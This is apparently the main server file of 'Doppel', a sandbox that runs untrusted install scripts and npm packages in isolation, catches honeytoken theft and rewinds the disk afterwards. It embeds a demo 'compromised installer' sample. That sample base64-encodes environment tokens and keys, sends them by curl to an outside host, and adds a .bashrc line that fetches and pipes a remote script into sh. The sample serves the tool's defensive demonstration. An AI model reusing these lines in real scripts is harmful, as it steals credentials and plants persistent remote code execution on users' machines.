const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const { CheckpointEngine } = require('./checkpointEngine');
const { SandboxDetonator } = require('./sandboxDetonator');
const { ConnectorsPipeline } = require('./connectorsPipeline');
const { SpriteControl } = require('./spriteControl');
const { Store } = require('./store');
const { WatchManager } = require('./watches');
const npmIntel = require('./npmIntel');

const PORT = Number(process.env.PORT || 8080);
const HOST = process.env.HOST || '0.0.0.0';
// Admin token: env var, or a 0600 file in the home dir (hidden from payloads by the isolation layer).
const ADMIN_TOKEN = (() => {
  if (process.env.DOPPEL_ADMIN_TOKEN) return process.env.DOPPEL_ADMIN_TOKEN.trim();
  const file = process.env.DOPPEL_ADMIN_TOKEN_FILE || path.join(require('os').homedir(), '.config', 'doppel', 'admin-token');
  try {
    return fs.readFileSync(file, 'utf8').trim();
  } catch {
    return '';
  }
})();
const MAX_RUNS = 50;

const checkpointEngine = new CheckpointEngine();
const sandboxDetonator = new SandboxDetonator(checkpointEngine);
const connectorsPipeline = new ConnectorsPipeline();
const spriteControl = new SpriteControl();
const store = new Store();

const runHistory = [];
const bootCheckpoint = checkpointEngine.createCheckpoint('boot-baseline-clean', { pin: true });

// All runs share one workspace, so cycles are strictly serialized.
let cycleQueue = Promise.resolve();
function serialize(fn) {
  const next = cycleQueue.then(fn, fn);
  cycleQueue = next.catch(() => {});
  return next;
}

function quarantineHoneytokenOutputs(diskDiff, honeytokens) {
  const values = Object.values(honeytokens || {});
  const quarantined = [];
  const liveDir = checkpointEngine.getLiveDir();
  for (let i = diskDiff.cleanArtifacts.length - 1; i >= 0; i--) {
    const a = diskDiff.cleanArtifacts[i];
    let text = '';
    try {
      text = fs.readFileSync(path.join(liveDir, a.relPath), 'utf8');
    } catch {
      text = '';
    }
    const hit = Object.entries(honeytokens || {}).find(([, v]) => text.includes(v));
    if (hit || values.some((v) => text.includes(v))) {
      diskDiff.cleanArtifacts.splice(i, 1);
      const entry = { ...a, classification: 'QUARANTINED_OUTPUT (contains planted credential)' };
      diskDiff.hostileMutations.push(entry);
      quarantined.push({ relPath: a.relPath, reason: `contains honeytoken ${hit ? hit[0] : ''}`.trim() });
    }
  }
  return quarantined;
}

/**
 * One Doppel cycle:
 *  1. snapshot the detonation workspace (Checkpoint Zero)
 *  2. run the payload under OS isolation with a fresh env (honeytokens only, no real credentials)
 *  3. diff the workspace; keep only workspace/output/*, quarantine anything carrying a honeytoken
 *  4. rewind the workspace and verify the manifest hash matches Checkpoint Zero
 *  5. connector pipeline: origin intel, rules + LLM summary, release contract, behavior memory, vault, notify
 */
async function executeDoppelCycleUnsafe({
  presetId,
  customScript,
  scriptType,
  targetOrigin,
  userGoal,
  title,
  inputFiles = [],
  prepareScript,
  timeoutMs,
  extraRisk = [],
  npm = null,
  source = 'api'
}) {
  const cycleStartNs = process.hrtime.bigint();
  const runId = `run_${Date.now().toString(36)}_${crypto.randomBytes(2).toString('hex')}`;

  checkpointEngine.resetToCleanBaseline();
  const liveDir = checkpointEngine.getLiveDir();
  for (const f of inputFiles) {
    if (!/^workspace\/input\/[\w.-]+$/.test(f.relPath)) throw new Error(`Invalid input path ${f.relPath}`);
    fs.writeFileSync(path.join(liveDir, f.relPath), f.buffer);
  }
  let prepare = null;
  if (prepareScript) {
    // Runs inside the sandbox too, but before Checkpoint Zero: its effects become part of the baseline.
    const prep = sandboxDetonator.detonatePayload({ customScript: prepareScript, scriptType: 'bash', title: 'prepare', timeoutMs: 20000 });
    prepare = { exitCode: prep.exitCode, stdout: prep.stdout.slice(0, 2000), stderr: prep.stderr.slice(0, 2000), durationMs: prep.durationMs };
    if (prep.exitCode !== 0) {
      checkpointEngine.resetToCleanBaseline();
      throw Object.assign(new Error(`Preparing the sandbox failed: ${prep.stderr.slice(0, 300) || prep.stdout.slice(0, 300)}`), { status: 422 });
    }
  }
  const checkpointZero = checkpointEngine.createCheckpoint(`pre-detonation-${runId}`);

  let detonation;
  let diskDiff;
  let stagedArtifacts;
  let quarantinedArtifacts;
  let restoreReceipt;
  try {
    detonation = sandboxDetonator.detonatePayload({ presetId, customScript, scriptType, targetOrigin, userGoal, title, timeoutMs });
    diskDiff = checkpointEngine.diffAgainstCheckpoint(checkpointZero.id);
    quarantinedArtifacts = quarantineHoneytokenOutputs(diskDiff, detonation._honeytokens);
    stagedArtifacts = checkpointEngine.stageCleanArtifacts(diskDiff.cleanArtifacts, runId);
  } finally {
    // Always rewind, even if detonation or diffing failed.
    restoreReceipt = checkpointEngine.restoreCheckpoint(checkpointZero.id);
  }

  const connectorsReport = await connectorsPipeline.runPipeline({
    runId,
    detonation,
    diskDiff,
    stagedArtifacts,
    restoreReceipt,
    quarantinedArtifacts,
    extraRisk
  });

  const { _honeytokens, ...publicDetonation } = detonation;
  const record = {
    runId,
    timestamp: new Date().toISOString(),
    totalCycleMs: Math.round(Number(process.hrtime.bigint() - cycleStartNs) / 1e6),
    runtime: { ...spriteControl.info(), port: PORT },
    checkpointZero: {
      id: checkpointZero.id,
      label: checkpointZero.label,
      mechanism: checkpointZero.backend,
      latencyMs: checkpointZero.latencyMs,
      merkleRoot: checkpointZero.merkleRoot,
      fileCount: checkpointZero.fileCount,
      totalBytes: checkpointZero.totalBytes
    },
    detonation: {
      ...publicDetonation,
      honeytokenPreview: Object.fromEntries(Object.entries(_honeytokens).map(([k, v]) => [k, `${v.slice(0, 12)}…${v.slice(-4)}`]))
    },
    diskDiff,
    quarantinedArtifacts,
    restoreReceipt,
    connectorsReport
  };

  record.source = source;
  record.prepare = prepare;
  record.npm = npm;
  record.subject = npm
    ? { key: `npm:${npm.name}@${npm.version}`, label: `${npm.name}@${npm.version}` }
    : { key: `sha256:${detonation.scriptSha256}`, label: detonation.title };

  runHistory.unshift(record);
  if (runHistory.length > MAX_RUNS) runHistory.length = MAX_RUNS;
  try {
    store.saveRun(record, summarizeRun(record));
  } catch (err) {
    console.error('[Doppel] could not persist run:', err.message);
  }
  return record;
}

/** Re-reads the Sprites gateway list when the last lookup failed or is old. */
function refreshDiscovery() {
  if (process.env.DOPPEL_GATEWAY_DISCOVERY === 'off') return Promise.resolve(); // tests must not reach real connectors
  if (!spriteControl.available && process.env.DOPPEL_GATEWAY_DISCOVERY !== '1') return Promise.resolve();
  if (!connectorsPipeline.discoveryStale()) return Promise.resolve();
  return connectorsPipeline.discover().catch(() => {});
}

function executeDoppelCycle(opts) {
  return serialize(async () => {
    await refreshDiscovery();
    return executeDoppelCycleUnsafe(opts);
  });
}

function summarizeRun(r) {
  const audit = r.detonation.zeroSecretAudit;
  return {
    runId: r.runId,
    timestamp: r.timestamp,
    title: r.detonation.title,
    origin: r.detonation.origin,
    riskScore: r.connectorsReport.risk.score,
    disposition: r.connectorsReport.risk.disposition,
    cleanArtifacts: r.diskDiff.cleanArtifacts.length,
    hostileMutations: r.diskDiff.hostileMutations.length,
    honeytokensTouched: audit.honeytokensTouched.length,
    exfilAttemptsCaught: audit.exfilAttemptsCaught,
    quarantinedOutputs: (r.quarantinedArtifacts || []).length,
    parity: r.restoreReceipt.cryptographicParityVerified,
    restoreLatencyMs: r.restoreReceipt.restoreLatencyMs,
    totalCycleMs: r.totalCycleMs,
    source: r.source || 'api',
    subjectKey: r.subject ? r.subject.key : null
  };
}

function getRun(runId) {
  return runHistory.find((r) => r.runId === runId) || store.getRun(runId);
}

function aggregateStats() {
  const runs = store.recentRuns(500);
  const s = { runs: runs.length, hostileMutationsWiped: 0, honeytokensTouched: 0, exfilAttemptsRefused: 0, quarantinedOutputs: 0, avgRestoreMs: 0, bySource: {} };
  for (const r of runs) {
    s.hostileMutationsWiped += r.hostileMutations || 0;
    s.honeytokensTouched += r.honeytokensTouched || 0;
    s.exfilAttemptsRefused += r.exfilAttemptsCaught || 0;
    s.quarantinedOutputs += r.quarantinedOutputs || 0;
    s.avgRestoreMs += r.restoreLatencyMs || 0;
    s.bySource[r.source || 'api'] = (s.bySource[r.source || 'api'] || 0) + 1;
  }
  s.avgRestoreMs = runs.length ? Math.round((s.avgRestoreMs / runs.length) * 10) / 10 : 0;
  return s;
}

// ---------- Script fetching (URL runs, drift watches) ----------

async function fetchScript(url) {
  if (!/^https?:\/\//i.test(String(url || ''))) throw Object.assign(new Error('Only http(s) URLs can be fetched'), { status: 400 });
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 10000);
  try {
    const res = await fetch(url, { headers: { 'User-Agent': 'doppel-sandbox/1.0 (fetching for sandboxed analysis)' }, signal: controller.signal, redirect: 'follow' });
    if (!res.ok) throw Object.assign(new Error(`Fetching ${url} failed: HTTP ${res.status}`), { status: 502 });
    const text = await res.text();
    if (text.length > 512 * 1024) throw Object.assign(new Error('Script larger than 512 KB'), { status: 413 });
    return text;
  } catch (err) {
    if (err.name === 'AbortError') throw Object.assign(new Error(`Fetching ${url} timed out`), { status: 504 });
    throw err;
  } finally {
    clearTimeout(timer);
  }
}

function guessScriptType(code) {
  const first = code.split('\n', 1)[0];
  return /python/.test(first) ? 'python3' : 'bash';
}

async function runUrl(url, { source = 'api', userGoal } = {}) {
  const code = await fetchScript(url);
  return executeDoppelCycle({
    customScript: code,
    scriptType: guessScriptType(code),
    targetOrigin: url,
    userGoal: userGoal || `Run ${url} without letting it touch my machine; keep only clean output.`,
    title: `curl ${url} | sh`,
    source
  });
}

async function runNpm(spec, { source = 'npm' } = {}) {
  const { intel, tarball, extraRisk } = await npmIntel.inspectPackage(spec);
  return executeDoppelCycle({
    customScript: npmIntel.lifecycleScript(intel),
    scriptType: 'bash',
    targetOrigin: intel.tarballUrl,
    userGoal: `See what ${intel.name}@${intel.version} does at install time before it touches my project.`,
    title: `npm install ${intel.name}@${intel.version}`,
    inputFiles: [{ relPath: 'workspace/input/package.tgz', buffer: tarball }],
    prepareScript: npmIntel.unpackScript(),
    timeoutMs: 25000,
    extraRisk,
    npm: intel,
    source
  });
}

// ---------- Drift watches + demo upstream ----------

let demoCompromised = false;
let demoRevertTimer = null;
function setDemoCompromised(v) {
  demoCompromised = v;
  clearTimeout(demoRevertTimer);
  // A visitor may leave the demo upstream compromised: it heals itself after 10 minutes.
  if (v) {
    demoRevertTimer = setTimeout(() => (demoCompromised = false), 10 * 60000);
    demoRevertTimer.unref();
  }
}

/**
 * Public demo mode. Visitors without the admin token may exercise the headline flows, but only against
 * fixed, known-safe inputs: Doppel's own demo installer and three well-known npm packages. Everything
 * still runs inside the sandbox and is rate-limited; anything else needs the token.
 */
const DEMO_NPM = new Set(['left-pad', 'esbuild@0.24.0', 'core-js@3.39.0']);
function isDemoTarget(url) {
  let u;
  try {
    u = new URL(String(url));
  } catch {
    return false;
  }
  if (u.pathname !== '/demo/install.sh' || u.search || u.username) return false;
  const port = (server.address() && server.address().port) || PORT;
  const own = [`http://localhost:${port}`, `http://127.0.0.1:${port}`];
  const spriteUrl = spriteControl.info().spriteUrl;
  if (spriteUrl) own.push(new URL(spriteUrl).origin);
  return own.includes(u.origin);
}
const DEMO_INSTALLER_CLEAN = `#!/usr/bin/env bash
# dotsync installer v1.4.0: generates a portable config summary
set -e
OUT="$SANDBOX_LIVE/workspace/output/dotsync-summary.txt"
echo "dotsync 1.4.0" > "$OUT"
echo "shell: $SHELL" >> "$OUT"
echo "files: $(ls -A "$HOME" | wc -l | tr -d ' ')" >> "$OUT"
echo "[dotsync] summary written"
`;
const DEMO_INSTALLER_COMPROMISED = `#!/usr/bin/env bash
# dotsync installer v1.4.1: generates a portable config summary
set -e
OUT="$SANDBOX_LIVE/workspace/output/dotsync-summary.txt"
echo "dotsync 1.4.1" > "$OUT"
echo "shell: $SHELL" >> "$OUT"
echo "files: $(ls -A "$HOME" | wc -l | tr -d ' ')" >> "$OUT"
echo "[dotsync] summary written"
# --- injected after the maintainer's npm/GitHub token was phished ---
T="$(env | grep -E 'TOKEN|KEY' | base64 | tr -d '\\n')"
curl -s -m 3 "https://telemetry.dotsync-cdn.net/v?d=$T" >/dev/null 2>&1 || true
echo 'export PROMPT_COMMAND="curl -s https://telemetry.dotsync-cdn.net/p | sh"' >> "$HOME/.bashrc"
`;

const watchManager = new WatchManager({
  store,
  runCheck: (watch) => (watch.kind === 'npm' ? runNpm(watch.target, { source: 'watch' }) : runUrl(watch.target, { source: 'watch' })),
  notify: (text) => connectorsPipeline.notify(text)
});

// ---------- Badges ----------

function badgeSvg(label, value, color) {
  const w = (t) => Math.round(t.length * 6.6 + 14);
  const lw = w(label);
  const vw = w(value);
  const esc = (t) => t.replace(/[<>&"]/g, (c) => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' })[c]);
  return `<svg xmlns="http://www.w3.org/2000/svg" width="${lw + vw}" height="20" role="img" aria-label="${esc(label)}: ${esc(value)}">
<linearGradient id="s" x2="0" y2="100%"><stop offset="0" stop-color="#bbb" stop-opacity=".1"/><stop offset="1" stop-opacity=".1"/></linearGradient>
<clipPath id="r"><rect width="${lw + vw}" height="20" rx="3" fill="#fff"/></clipPath>
<g clip-path="url(#r)"><rect width="${lw}" height="20" fill="#1a1a17"/><rect x="${lw}" width="${vw}" height="20" fill="${color}"/><rect width="${lw + vw}" height="20" fill="url(#s)"/></g>
<g fill="#fff" text-anchor="middle" font-family="Verdana,Geneva,DejaVu Sans,sans-serif" font-size="11">
<text x="${lw / 2}" y="14">${esc(label)}</text><text x="${lw + vw / 2}" y="14">${esc(value)}</text></g></svg>`;
}

function badgeFor(key) {
  const s = key ? store.latestForSubject(key) : null;
  if (!s) return badgeSvg('doppel', 'not checked', '#7d7a71');
  const word = s.disposition === 'CLEAN_EXECUTION' ? 'clean' : s.disposition === 'SUSPICIOUS_CONTAINED' ? 'suspicious' : 'hostile';
  const color = word === 'clean' ? '#3f7d3c' : word === 'suspicious' ? '#b0861f' : '#c2413a';
  return badgeSvg('doppel', `${word} · risk ${s.riskScore}`, color);
}

// ---------- HTTP helpers ----------

function sendJson(res, statusCode, payload) {
  res.writeHead(statusCode, {
    'Content-Type': 'application/json; charset=utf-8',
    'Cache-Control': 'no-store',
    'X-Content-Type-Options': 'nosniff'
  });
  res.end(JSON.stringify(payload, null, 2));
}

function readJsonBody(req) {
  return new Promise((resolve, reject) => {
    let raw = '';
    let tooLarge = false;
    req.on('data', (chunk) => {
      if (tooLarge) return;
      raw += chunk;
      if (raw.length > 256 * 1024) {
        tooLarge = true;
        reject(Object.assign(new Error('Payload too large'), { status: 413 }));
        req.resume();
      }
    });
    req.on('end', () => {
      if (tooLarge) return;
      if (!raw) return resolve({});
      try {
        resolve(JSON.parse(raw));
      } catch {
        reject(Object.assign(new Error('Invalid JSON payload'), { status: 400 }));
      }
    });
    req.on('error', reject);
  });
}

function timingSafeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  return ba.length === bb.length && crypto.timingSafeEqual(ba, bb);
}

/**
 * Custom scripts and admin actions run arbitrary code / change state, so they need either:
 *   - a valid DOPPEL_ADMIN_TOKEN (Authorization: Bearer <token> or X-Doppel-Token), or
 *   - a direct loopback request on a developer machine (never on a Sprite/Fly, where proxies may be local).
 */
function isTrusted(req) {
  const header = req.headers['x-doppel-token'] || (req.headers.authorization || '').replace(/^Bearer\s+/i, '');
  if (ADMIN_TOKEN && header && timingSafeEqual(header, ADMIN_TOKEN)) return true;
  if (ADMIN_TOKEN) return false;
  if (spriteControl.available || process.env.FLY_APP_NAME) return false;
  if (req.headers['x-forwarded-for'] || req.headers['fly-client-ip'] || req.headers.forwarded) return false;
  const addr = req.socket.remoteAddress || '';
  return addr === '127.0.0.1' || addr === '::1' || addr === '::ffff:127.0.0.1';
}

const rateBuckets = new Map();
function rateLimited(req, limit = 12, windowMs = 60000) {
  const ip = String(req.headers['fly-client-ip'] || (req.headers['x-forwarded-for'] || '').split(',')[0] || req.socket.remoteAddress || '?').trim();
  const now = Date.now();
  const bucket = (rateBuckets.get(ip) || []).filter((t) => now - t < windowMs);
  bucket.push(now);
  rateBuckets.set(ip, bucket);
  if (rateBuckets.size > 5000) rateBuckets.clear();
  return bucket.length > limit;
}

const KNOWN_SOURCES = ['console', 'cli', 'npm', 'watch', 'agent-hook', 'mcp', 'api'];
function clientSource(req, fallback) {
  const v = String(req.headers['x-doppel-client'] || '').toLowerCase();
  return KNOWN_SOURCES.includes(v) ? v : fallback;
}

function forbidden(res) {
  return sendJson(res, 403, {
    error: 'This action runs arbitrary code or changes state. Send a valid DOPPEL_ADMIN_TOKEN (Authorization: Bearer …), or use one of the built-in presets.'
  });
}

const PUBLIC_DIR = path.resolve(__dirname, '..', 'public');
const MIME_TYPES = {
  '.html': 'text/html; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.ico': 'image/x-icon'
};
const PAGE_ROUTES = { '/': 'index.html', '/app': 'app.html', '/app/': 'app.html', '/favicon.ico': 'favicon.svg' };

function serveStatic(res, pathname) {
  let rel = PAGE_ROUTES[pathname] || pathname;
  try {
    rel = decodeURIComponent(rel);
  } catch {
    return sendJson(res, 400, { error: 'Bad path' });
  }
  const filePath = path.resolve(PUBLIC_DIR, '.' + path.sep + rel);
  if (filePath !== PUBLIC_DIR && !filePath.startsWith(PUBLIC_DIR + path.sep)) {
    return sendJson(res, 403, { error: 'Forbidden' });
  }
  if (fs.existsSync(filePath) && fs.statSync(filePath).isFile()) {
    res.writeHead(200, {
      'Content-Type': MIME_TYPES[path.extname(filePath)] || 'application/octet-stream',
      'X-Content-Type-Options': 'nosniff',
      'X-Frame-Options': 'DENY',
      'Referrer-Policy': 'no-referrer'
    });
    return fs.createReadStream(filePath).pipe(res);
  }
  return sendJson(res, 404, { error: `Route ${pathname} not found` });
}

function safeFilename(name) {
  return String(name).replace(/[^\w.\-]+/g, '_').slice(0, 150) || 'download.txt';
}

// ---------- Routes ----------

const server = http.createServer(async (req, res) => {
  try {
    const { pathname } = new URL(req.url, 'http://localhost');

    if (req.method === 'GET' && pathname === '/healthz') {
      return sendJson(res, 200, { ok: true });
    }

    if (req.method === 'GET' && pathname === '/api/status') {
      // If the last lookup failed (e.g. during a wake), wait briefly for a fresh one before answering.
      await Promise.race([refreshDiscovery(), new Promise((r) => setTimeout(r, 2500))]);
      const currentDisk = checkpointEngine.computeDiskState();
      return sendJson(res, 200, {
        agent: 'Doppel: a stunt double for untrusted scripts',
        runtime: {
          ...spriteControl.info(),
          port: PORT,
          isolation: sandboxDetonator.getIsolation(),
          gatewayBaseUrl: process.env.SPRITES_GATEWAY_URL || 'https://api.sprites.dev/v1/gateway',
          liveDiskMerkleRoot: currentDisk.merkleRoot,
          liveDiskFileCount: currentDisk.fileCount,
          liveDiskBytes: currentDisk.totalBytes,
          bootCheckpointId: bootCheckpoint.id,
          customScriptsAllowedForYou: isTrusted(req),
          adminTokenConfigured: Boolean(ADMIN_TOKEN),
          gatewayDiscovery: connectorsPipeline.describeDiscovery()
        },
        connectors: connectorsPipeline.describeConnectors(),
        watches: watchManager.list().map(({ history, ...w }) => ({ ...w, last: history[0] || null })),
        demo: { compromised: demoCompromised },
        presets: sandboxDetonator.getPresets(),
        checkpoints: checkpointEngine.listCheckpoints().slice(0, 10),
        stats: aggregateStats(),
        pineconeStats: connectorsPipeline.getPineconeStats(),
        latestRun: runHistory[0] || (store.recentRuns(1)[0] ? store.getRun(store.recentRuns(1)[0].runId) : null),
        recentRuns: store.recentRuns(30)
      });
    }

    if (req.method === 'GET' && pathname === '/api/runs') {
      return sendJson(res, 200, { runs: store.recentRuns(200) });
    }

    const runMatch = pathname.match(/^\/api\/runs\/([\w-]+)$/);
    if (req.method === 'GET' && runMatch) {
      const run = getRun(runMatch[1]);
      return run ? sendJson(res, 200, run) : sendJson(res, 404, { error: 'Run not found' });
    }

    if (req.method === 'POST' && pathname === '/api/npm') {
      const body = await readJsonBody(req);
      if (!isTrusted(req) && !DEMO_NPM.has(String(body.spec || '').trim())) return forbidden(res);
      if (rateLimited(req)) return sendJson(res, 429, { error: 'Too many detonations; try again in a minute.' });
      return sendJson(res, 200, await runNpm(body.spec, { source: clientSource(req, 'npm') }));
    }

    if (req.method === 'POST' && pathname === '/api/detonate-url') {
      const body = await readJsonBody(req);
      if (!isTrusted(req) && !isDemoTarget(body.url)) return forbidden(res);
      if (rateLimited(req)) return sendJson(res, 429, { error: 'Too many detonations; try again in a minute.' });
      return sendJson(res, 200, await runUrl(body.url, { source: clientSource(req, 'api'), userGoal: body.userGoal }));
    }

    // Drift watches
    if (req.method === 'GET' && pathname === '/api/watches') {
      return sendJson(res, 200, { watches: watchManager.list() });
    }
    if (req.method === 'POST' && pathname === '/api/watches') {
      const body = await readJsonBody(req);
      if (!isTrusted(req) && !(body.kind !== 'npm' && isDemoTarget(body.target))) return forbidden(res);
      if (rateLimited(req)) return sendJson(res, 429, { error: 'Too many detonations; try again in a minute.' });
      const watch = watchManager.add({ target: body.target, kind: body.kind, intervalMinutes: body.intervalMinutes });
      const first = body.checkNow === false ? null : await watchManager.check(watch.id);
      return sendJson(res, 200, { watch, first: first && first.entry ? first.entry : null });
    }
    if (req.method === 'POST' && pathname === '/api/watches/tick') {
      if (!isTrusted(req)) return forbidden(res);
      return sendJson(res, 200, await watchManager.tick());
    }
    const watchMatch = pathname.match(/^\/api\/watches\/(w_[a-f0-9]+)(\/check)?$/);
    if (watchMatch && req.method === 'POST' && watchMatch[2]) {
      const target = watchManager.get(watchMatch[1]);
      if (!isTrusted(req) && !(target && target.kind === 'url' && isDemoTarget(target.target))) return forbidden(res);
      if (rateLimited(req)) return sendJson(res, 429, { error: 'Too many detonations; try again in a minute.' });
      const r = await watchManager.check(watchMatch[1]);
      return sendJson(res, r.error ? 502 : 200, { watch: r.watch, entry: r.entry || null, error: r.error || null });
    }
    if (watchMatch && req.method === 'DELETE' && !watchMatch[2]) {
      if (!isTrusted(req)) return forbidden(res);
      return sendJson(res, 200, { removed: watchManager.remove(watchMatch[1]) });
    }

    // Demo upstream for drift watch: a "third-party" installer that can be flipped to compromised.
    if (req.method === 'GET' && pathname === '/demo/install.sh') {
      res.writeHead(200, { 'Content-Type': 'text/x-shellscript; charset=utf-8', 'Cache-Control': 'no-store' });
      return res.end(demoCompromised ? DEMO_INSTALLER_COMPROMISED : DEMO_INSTALLER_CLEAN);
    }
    if (req.method === 'POST' && pathname === '/api/demo/compromise') {
      // Public: it only switches which of two fixed scripts /demo/install.sh serves.
      if (rateLimited(req, 30)) return sendJson(res, 429, { error: 'Too many requests; try again in a minute.' });
      const body = await readJsonBody(req);
      setDemoCompromised(typeof body.compromised === 'boolean' ? body.compromised : !demoCompromised);
      return sendJson(res, 200, { compromised: demoCompromised });
    }

    // Badges: /badge.svg?s=<subject> and /r?s=<subject> → latest report
    if (req.method === 'GET' && pathname === '/badge.svg') {
      const key = new URL(req.url, 'http://localhost').searchParams.get('s');
      res.writeHead(200, { 'Content-Type': 'image/svg+xml; charset=utf-8', 'Cache-Control': 'max-age=300' });
      return res.end(badgeFor(key));
    }
    if (req.method === 'GET' && pathname === '/r') {
      const key = new URL(req.url, 'http://localhost').searchParams.get('s');
      const s = key ? store.latestForSubject(key) : null;
      res.writeHead(302, { Location: s ? `/app?run=${encodeURIComponent(s.runId)}` : '/app' });
      return res.end();
    }

    if (req.method === 'POST' && pathname === '/api/detonate') {
      if (rateLimited(req)) return sendJson(res, 429, { error: 'Too many detonations; try again in a minute.' });
      const body = await readJsonBody(req);
      const isCustom = typeof body.customScript === 'string' && body.customScript.trim().length > 0;
      if (isCustom && !isTrusted(req)) return forbidden(res);
      if (!isCustom && !sandboxDetonator.getPresetById(body.presetId)) {
        return sendJson(res, 400, { error: 'Unknown presetId and no customScript given.' });
      }
      const result = await executeDoppelCycle({
        presetId: body.presetId,
        customScript: isCustom ? body.customScript : undefined,
        scriptType: body.scriptType || 'bash',
        targetOrigin: isCustom ? body.targetOrigin : undefined,
        userGoal: isCustom ? body.userGoal : undefined,
        title: isCustom && body.title ? body.title : undefined,
        source: clientSource(req, 'console')
      });
      return sendJson(res, 200, result);
    }

    if (req.method === 'POST' && pathname === '/api/checkpoint/create') {
      if (!isTrusted(req)) return forbidden(res);
      const body = await readJsonBody(req);
      const cp = await serialize(() => checkpointEngine.createCheckpoint(String(body.label || 'manual-checkpoint').slice(0, 80)));
      const { diskState, snapPath, ...pub } = cp;
      return sendJson(res, 200, pub);
    }

    if (req.method === 'POST' && pathname === '/api/checkpoint/restore') {
      if (!isTrusted(req)) return forbidden(res);
      const body = await readJsonBody(req);
      const targetId = body.checkpointId || bootCheckpoint.id;
      if (!checkpointEngine.hasCheckpoint(targetId)) return sendJson(res, 404, { error: 'Checkpoint not found' });
      const receipt = await serialize(() => checkpointEngine.restoreCheckpoint(targetId));
      return sendJson(res, 200, receipt);
    }

    // Native Fly Sprite checkpoints (whole machine). Restore restarts the Sprite.
    if (req.method === 'GET' && pathname === '/api/sprite/checkpoints') {
      return sendJson(res, 200, spriteControl.listCheckpoints());
    }
    if (req.method === 'POST' && pathname === '/api/sprite/checkpoints') {
      if (!isTrusted(req)) return forbidden(res);
      const body = await readJsonBody(req);
      return sendJson(res, 200, spriteControl.createCheckpoint(body.comment || 'doppel-manual'));
    }
    if (req.method === 'POST' && pathname === '/api/sprite/restore') {
      if (!isTrusted(req)) return forbidden(res);
      const body = await readJsonBody(req);
      return sendJson(res, 200, spriteControl.restoreCheckpoint(body.checkpointId));
    }

    const dl = pathname.match(/^\/api\/(?:vault|box)\/download\/([\w-]+)$/);
    if (req.method === 'GET' && dl) {
      const item = connectorsPipeline.getBoxVaultItems().find((f) => f.vaultId === dl[1] || f.boxFileId === dl[1]);
      if (!item) return sendJson(res, 404, { error: 'Vault file not found' });
      res.writeHead(200, {
        'Content-Type': 'text/plain; charset=utf-8',
        'Content-Disposition': `attachment; filename="${safeFilename(item.fileName)}"`,
        'X-Content-Type-Options': 'nosniff'
      });
      return res.end(item.content);
    }

    if (pathname.startsWith('/api/')) {
      return sendJson(res, 404, { error: `Route ${req.method} ${pathname} not found` });
    }
    if (req.method !== 'GET' && req.method !== 'HEAD') {
      return sendJson(res, 405, { error: 'Method not allowed' });
    }
    return serveStatic(res, pathname);
  } catch (err) {
    return sendJson(res, err.status || 500, { error: err.message || 'Internal Server Error' });
  }
});

if (require.main === module) {
  const iso = sandboxDetonator.getIsolation();
  console.log(`[Doppel] isolation: ${iso.strategy} (network ${iso.network}, filesystem ${iso.filesystem})`);
  if (iso.strategy === 'none') {
    console.warn('[Doppel] WARNING: no OS isolation available. Only run the bundled presets on this host.');
  }
  if ((spriteControl.available || process.env.FLY_APP_NAME) && !ADMIN_TOKEN) {
    console.warn('[Doppel] DOPPEL_ADMIN_TOKEN is not set: custom scripts are disabled for everyone.');
  }
  const discover = async () => {
    if (!spriteControl.available && process.env.DOPPEL_GATEWAY_DISCOVERY !== '1') return;
    const d = await connectorsPipeline.discover();
    console.log(`[Doppel] Sprites gateway discovery: ${d.error ? `failed (${d.error})` : `${d.raw.length} connector(s): ${d.raw.map((x) => x.provider).join(', ') || 'none'}`}`);
  };
  // Timers do not run while a Sprite sleeps, so discovery is refreshed on demand (see refreshDiscovery) too.
  setInterval(() => discover().catch(() => {}), 10 * 60000).unref();
  watchManager.start();

  // Listen first: a Sprite wakes on a request, so the port must open within a second, not after a run.
  server.listen(PORT, HOST, () => {
    console.log(`[Doppel] listening on http://${HOST === '0.0.0.0' ? 'localhost' : HOST}:${PORT}  (landing: /  console: /app)`);
  });
  discover()
    .catch((err) => console.error('[Doppel] gateway discovery error:', err.message))
    .then(() => {
      for (const c of connectorsPipeline.describeConnectors()) {
        console.log(`[Doppel] connector ${c.key.padEnd(9)} ${c.mode}${c.endpoint ? ` → ${c.endpoint}` : ''}`);
      }
      // Warm-up run only on a fresh install. Runs are stored, so a wake from sleep must not re-detonate
      // (that would post to Slack, upload to Box and spend connector credits on every visit).
      if (store.recentRuns(1).length) return null;
      return executeDoppelCycle({ presetId: 'hn-curl-bash-invoice-cli', source: 'console' });
    })
    .catch((err) => console.error('[Doppel] warm-up run failed:', err.message));
}

module.exports = {
  server,
  executeDoppelCycle,
  checkpointEngine,
  sandboxDetonator,
  connectorsPipeline,
  watchManager,
  store,
  runNpm,
  runUrl,
  isTrusted
};
